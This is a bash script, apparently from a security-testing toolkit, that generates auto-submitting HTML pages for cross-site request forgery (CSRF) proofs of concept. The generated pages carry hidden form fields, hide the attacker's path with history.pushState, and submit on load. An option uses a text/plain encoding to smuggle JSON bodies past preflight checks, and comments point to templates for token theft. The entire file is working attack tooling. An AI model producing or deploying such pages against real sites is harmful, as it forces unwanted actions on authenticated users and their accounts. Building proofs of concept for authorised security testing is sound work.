#!/usr/bin/env bash
# Generate a self-contained auto-submitting HTML CSRF PoC.
#   gen_poc.sh -u <action_url> [-m POST|GET] [-e urlencoded|text-plain|multipart] \
#              -p "name=value" [-p "name2=value2" ...] [-o poc.html]
# Notes:
#   -e text-plain  emits enctype="text/plain" (JSON-endpoint / no-preflight PoC). With a single -p whose
#                  name contains JSON, it's passed through verbatim so you can smuggle a JSON body.
#   history.pushState('','','/') hides the attacker path; the form auto-submits on load.
# For anything more exotic (double-submit CRLF, token-steal, CSPT2CSRF) use payloads/poc_templates.html.
set -u
URL=""; METHOD="POST"; ENCTYPE="application/x-www-form-urlencoded"; OUT=""; declare -a P=()
while [ $# -gt 0 ]; do case "$1" in
  -u) URL="$2"; shift 2;;
  -m) METHOD="$2"; shift 2;;
  -e) case "$2" in
        urlencoded) ENCTYPE="application/x-www-form-urlencoded";;
        text-plain) ENCTYPE="text/plain";;
        multipart)  ENCTYPE="multipart/form-data";;
        *) echo "bad -e: $2 (urlencoded|text-plain|multipart)" >&2; exit 2;;
      esac; shift 2;;
  -p) P+=("$2"); shift 2;;
  -o) OUT="$2"; shift 2;;
  *) echo "unknown arg: $1" >&2; exit 2;;
esac; done
[ -z "$URL" ] && { echo "usage: gen_poc.sh -u <url> [-m POST|GET] [-e enc] -p name=value ... [-o file]" >&2; exit 2; }

esc() { printf '%s' "$1" | sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g; s/"/\&quot;/g'; }

inputs=""
for kv in "${P[@]}"; do
  name="${kv%%=*}"; val="${kv#*=}"
  inputs+="    <input type=\"hidden\" name=\"$(esc "$name")\" value=\"$(esc "$val")\" />"$'\n'
done

read -r -d '' HTML <<EOF
<html>
  <!-- CSRF PoC (auto-submit). Load in a separate authenticated victim session. -->
  <body>
    <script>history.pushState('', '', '/')</script>
    <form action="$(esc "$URL")" method="${METHOD}" enctype="${ENCTYPE}" id="csrf">
${inputs}    </form>
    <script>document.getElementById('csrf').submit()</script>
  </body>
</html>
EOF

if [ -n "$OUT" ]; then printf '%s\n' "$HTML" > "$OUT"; echo "wrote $OUT"; else printf '%s\n' "$HTML"; fi
